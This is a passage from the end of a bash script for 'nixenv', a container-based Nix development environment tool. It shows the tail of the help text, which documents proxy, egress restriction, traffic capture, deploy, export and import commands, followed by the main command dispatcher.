                            Restarts a running project to apply
  proxy [up|reload|stop|status|logs [egress]|renew|remove-cert]
                            Shared Caddy reverse proxy (plus, for restricted
                            projects, the '$EGRESS_NAME' container running squid). 'up' starts it and routes
                            https://<project>-<port>.$PROXY_DOMAIN → nixenv-<project>:<port>
                            over network '$PROXY_NET' (projects auto-join on 'start').
                            Auto-starts on the first 'start' (PROXY_AUTOSTART=0 to skip).
                            Uses a trusted mkcert wildcard if mkcert is installed
                            (explains before 'mkcert -install'; PROXY_MKCERT_INSTALL=0
                            to skip trusting), else Caddy's internal CA.
                            'renew' reissues the cert; 'remove-cert' deletes it
                            (falls back to the internal CA). 'reload' applies
                            routing/allowlist changes without restarting it.
                            A restricted project may only reach its OWN URLs through
                            the proxy; list other projects in <target>/accept-from
                            ('*' = all), then 'proxy reload'
  restrict <project> [on|off]
                            Egress restriction — ON BY DEFAULT for every project:
                            it runs on its own INTERNAL network (no route out) and
                            can only reach hosts in <project>/allowed_hosts (the
                            forge domain is seeded automatically), via squid in
                            the '$EGRESS_NAME' container (default-deny). ssh/ports keep
                            working (relayed through the proxy). 'off' opts out
  allow <project> <host>…   Add validated egress host(s) (domain or IP) to
                            <project>/allowed_hosts and reload the proxy
  egress <project> [-f]     Show the project's egress log: allowed vs DENIED
                            domains (candidates to validate); -f follows live
  capture <project> [on [egress|ingress]|off|untrust|status|web|log [-f]|tui|har <file>|clear]
                            Record a RESTRICTED project's HTTP(S) traffic with
                            mitmproxy, behind squid (its rules still apply).
                            'egress' = its outbound requests (HTTPS decrypted: the
                            container trusts mitmproxy's CA — restart it after
                            the FIRST 'on'; the trust is then kept across 'off'
                            until 'untrust'); 'ingress' = requests to its
                            public URLs (via Caddy). Default: both.
                            'web' prints the mitmweb UI URL (<project>-mitm.$PROXY_DOMAIN),
                            'log -f' follows a one-line-per-request log, 'tui'
                            opens the recorded flows in mitmproxy's console UI,
                            'har' exports them. Captures hold tokens and cookies:
                            they stay owner-only in $EGRESS_DATA_DIR/captures
  deploy <project> [--agent=<socket>|--no-agent] [-- <command>…]
                            Open a shell in a THROWAWAY deploy container with
                            your ssh agent forwarded (never into the dev
                            container). Code = the app volume (shared, rw); git
                            identity + https credentials from the home seed;
                            same tools as the dev container; tmpfs home;
                            /deploy = a persistent state volume (created by
                            the first deploy, reused, never in the dev
                            container); removed on exit. Egress: the
                            project's allowed_hosts + <project>/deploy_hosts.
                            Host files: deploy_ssh_config, deploy_gitconfig,
                            deploy_known_hosts.
  deploy <project> allow <host>… | hosts | log [-f] | stop
                            Add deploy-only hosts / show what deploy can reach /
                            its egress log / remove a leftover deploy container
  ssh-config [--install]    Print (or install) the ~/.ssh/config Include so
                            'ssh <project>' works via each <project>/ssh/config
  ssh-config --remote[=<alias>|=off]   Let other machines reach the projects:
                            projects accept the keys that log in to this host,
                            and it prints the block for the OTHER machine's
                            ~/.ssh/config ('ssh <alias>.<project>' jumps here)
  up <project>              build if needed, then start the service
  stop [<project>]          Stop & remove the project's service container.
                            With NO project: stops every nixenv container,
                            including the shared proxy (volumes are untouched)
  logs <project>            Follow the service container logs
  delete <project>          Permanently remove a project (container; app, home,
                            databases and deploy state volumes; host dir) — prints the commands and
                            asks to confirm
  export <project> [file] [--with-home] [--force]
                            Archive the project (app + databases volumes, the
                            deploy state volume if it exists, and
                            its whole project dir except per-machine state) into
                            one .tar for another machine or a backup. Refuses
                            while it is running (--force snapshots live).
                            --with-home also archives the home volume and the
                            seed's git credentials — that archive is a SECRET.
  import <file> [new-name] [--force] [--yes]
                            Recreate a project from such an archive: restores the
                            volumes and settings (re-validated; engine
                            parameters, deploy configs and extra ssh keys only
                            after you confirm), chowns to YOUR uid, regenerates
                            passwd/shadow, ssh keys and a fresh SSH port, and
                            (without a home) seeds dotfiles, asking for a git
                            identity only if none came across.
  sync-home <project>       Refresh home dotfiles into the existing home volume:
                            embedded templates first, then per-project overrides
                            from <repo>/.nixenv/home/; backs up overwritten files,
                            keeps plugins/history/creds
  projects                  List projects with their SSH port and state
  ps [--json] [--watch [N]] What runs where: each project's state, the ports
                            its processes ACTUALLY listen on (probed via the
                            engine) with their proxy URLs, services, egress
                            settings and recently denied hosts. Also writes the
                            dashboard served at https://$PROXY_DOMAIN/ (refreshed
                            by run/stop/proxy up too); --watch rewrites it every
                            N seconds (default 5); --json prints status.json
  update                    Refresh flake.lock, then rebuild into the volume
  github-token [--clear|--status]
                            Store a GitHub token (asked once on the first build).
                            Optional: lifts GitHub's anonymous API limit of 60
                            requests/hour per IP — often hit behind a shared
                            office/VPN address. Stored in ~/.nixenv/github_token
  status                    Show context + volume + shared-profile state
  gc [--dry-run]            Garbage-collect the store: delete old generations and
                            every path no live profile needs — reclaims the space
                            left by packages removed from a flake. Prints the
                            before/after size; --dry-run only reports
  clean                     Delete the standalone volume (removes shared packages)
  install                   Copy this script onto your PATH (as '${INSTALL_NAME:-nixenv}')
  uninstall                 Remove the installed copy
  --version                 Print the version and exit

Per-project (runtime runs as non-root user '$APP_USER'):
  volume <project>_home → /home/$APP_USER  (seeded from <project>/home)
  volume <project>_app  → /app (or <project>/app_mount) — your code; WORKDIR
  <project>/home        → host seed for the home volume (.ssh, .zshrc, configs)
  <project>/app_mount   → custom container path for the code volume (opt; --app-path)
  <project>/port        → the project's stable random host SSH port
  <project>/ports       → extra published ports (one per line; via 'expose')
  <project>/limits      → memory=/cpus= limits for the container (via 'limits')
  <project>/env         → KEY=VALUE environment variables for the project AND
                          deploy containers (parsed, never sourced; mode 600)
  <project>/hosts.extra → extra /etc/hosts lines (native "ip name" format), merged
                          into /etc/hosts at container start (edit by hand or 'host')
  <project>/unrestricted → opt-OUT marker: egress restriction disabled for this
                          project ('restrict <p> off'; absent = restricted)
  <project>/allowed_hosts → validated egress hosts, one per line (via 'allow';
                          init seeds the forge domain from the clone URL)
  <project>/capture     → 'capture' on: the directions recorded (egress/ingress)

SSH: each project gets a random host port (stored once in <project>/port). The
container runs an unprivileged sshd (port 2222) via runit as '$APP_USER', key-only:
nixenv generates a per-project key in <project>/ssh/ and nothing else is accepted
(add your own keys to <project>/ssh/authorized_keys.extra). Use 'ssh-config
--install', then 'ssh <project>' (plain shell) or 'ssh <project>.<x>' (zmx session).

Environment overrides (the PROXY_* ones can also live in $NIXENV_CONFIG,
one KEY=VALUE per line; the environment wins):
  CONTAINER_ENGINE=${CONTAINER_ENGINE:-auto}   (docker|podman; auto-detects, asks if both)
  CONTEXT_DIR=$CONTEXT_DIR
  NIX_VOLUME=$NIX_VOLUME
  BUILDER_IMAGE=$BUILDER_IMAGE
  RUNTIME_IMAGE=$RUNTIME_IMAGE
  FLAKE_DIR=$FLAKE_DIR
  FLAKE_REF=$FLAKE_REF
  PROFILE=$PROFILE
  APP_USER=$APP_USER
  INSTALL_DIR=${INSTALL_DIR:-/usr/local/bin}   (install/uninstall target dir)
  INSTALL_NAME=${INSTALL_NAME:-nixenv}         (installed command name)
  PROXY_DOMAIN=$PROXY_DOMAIN            (base domain for the proxy)
  PROXY_NIP_DOMAIN=$PROXY_NIP_DOMAIN    (also route <project>-<port>-<this>, e.g. nip.io; empty = off)
  PROXY_BIND=$PROXY_BIND                (extra host IPs for the proxy's 80/443, e.g. your Tailscale IP)
  PROXY_NET=$PROXY_NET                  (shared user network)
  PROXY_HTTP_PORT=$PROXY_HTTP_PORT / PROXY_HTTPS_PORT=$PROXY_HTTPS_PORT   (host ports; use 8080/8443 for podman rootless)
  PROXY_AUTOSTART=$PROXY_AUTOSTART                     (auto-start the proxy on 'start'; 0 to disable)
  PROXY_MKCERT_INSTALL                        (1=run 'mkcert -install' on explicit 'proxy up';
                                               0=never trust — HTTPS works with a warning.
                                               Auto-start on 'start' defaults to 0)
  TEMPLATE_BASE=$TEMPLATE_BASE
                                              (where 'init --template=<name>' resolves short names)

Projects always live in $PROJECTS_DIR.

Examples:
  $0 build                                  # populate the volume once
  $0 init myapp                             # scaffold + prompt for git identity
  $0 init myapp git@github.com:me/app.git   # also clone into the app volume
  $0 init web git@github.com:me/web.git --app-path=/var/www/html   # custom mount
  $0 init myblog --template=wordpress       # ready-to-run WordPress stack
  $0 init myworker --template=cloudflare    # Cloudflare Workers + wrangler
  $0 start myapp                              # start the service (prints SSH port)
  $0 ssh myapp                              # SSH in as 'app'
  $0 shell myapp                            # interactive zsh via engine exec
  $0 proxy up                               # start the shared reverse proxy
  # then browse https://myapp-3000.$PROXY_DOMAIN/  (app listening on :3000)
  $0 stop myapp                             # stop the service

Skip the git prompt by exporting GIT_USER_NAME / GIT_USER_EMAIL before init.
EOF
}

main() {
  local cmd="${1:-}"; shift || true
  case "$cmd" in
    ""|-h|--help|help) usage; return 0;;
    # Before materialize_context on purpose: `--version` must work with no
    # engine, no network and no writes — it's what `brew test` runs.
    -v|--version|version) printf 'nixenv %s\n' "$NIXENV_VERSION"; return 0;;
    install)   cmd_install "$@"; return $?;;
    uninstall) cmd_uninstall "$@"; return $?;;
    # Plumbing for a laptop's ProxyCommand/KnownHostsCommand (SSH-04): it runs
    # on every connection, so no context write, and stdout is the answer only.
    ssh-config) case "${1:-}" in --port|--known-hosts) cmd_ssh_config "$@"; return $?;; esac;;
  esac

  # Always (re)materialise the embedded context first, then run from it.
  materialize_context

  case "$cmd" in
    build)    cmd_build "$@";;
    init)     cmd_init "$@";;
    start|run) cmd_run "$@";;
    up)       cmd_up "$@";;
    shell)    cmd_shell "$@";;
    ssh)      cmd_ssh "$@";;
    ssh-config) cmd_ssh_config "$@";;
    expose)   cmd_expose "$@";;
    host)     cmd_host "$@";;
    limits)   cmd_limits "$@";;
    proxy)    cmd_proxy "$@";;
    restrict) cmd_restrict "$@";;
    allow)    cmd_allow "$@";;
    egress)   cmd_egress "$@";;
    capture)  cmd_capture "$@";;
    deploy)   cmd_deploy "$@";;
    stop)     cmd_stop "$@";;
    logs)     cmd_logs "$@";;
    delete|rm) cmd_delete "$@";;
    sync-home) cmd_sync_home "$@";;
    export)   cmd_export "$@";;
    import)   cmd_import "$@";;
    projects) cmd_projects "$@";;
    ps)       cmd_ps "$@";;
    update)   cmd_update "$@";;
    github-token) cmd_github_token "$@";;
    status)   cmd_status "$@";;
    gc)       cmd_gc "$@";;
    clean)    cmd_clean "$@";;
    *) die "unknown command: $cmd (try '$0 --help')";;
  esac
}

# Run only when EXECUTED. When sourced (the test suite does this to unit-test
# the functions), define everything but perform no action.
if [ "${BASH_SOURCE[0]}" = "$0" ]; then
  main "$@"
fi
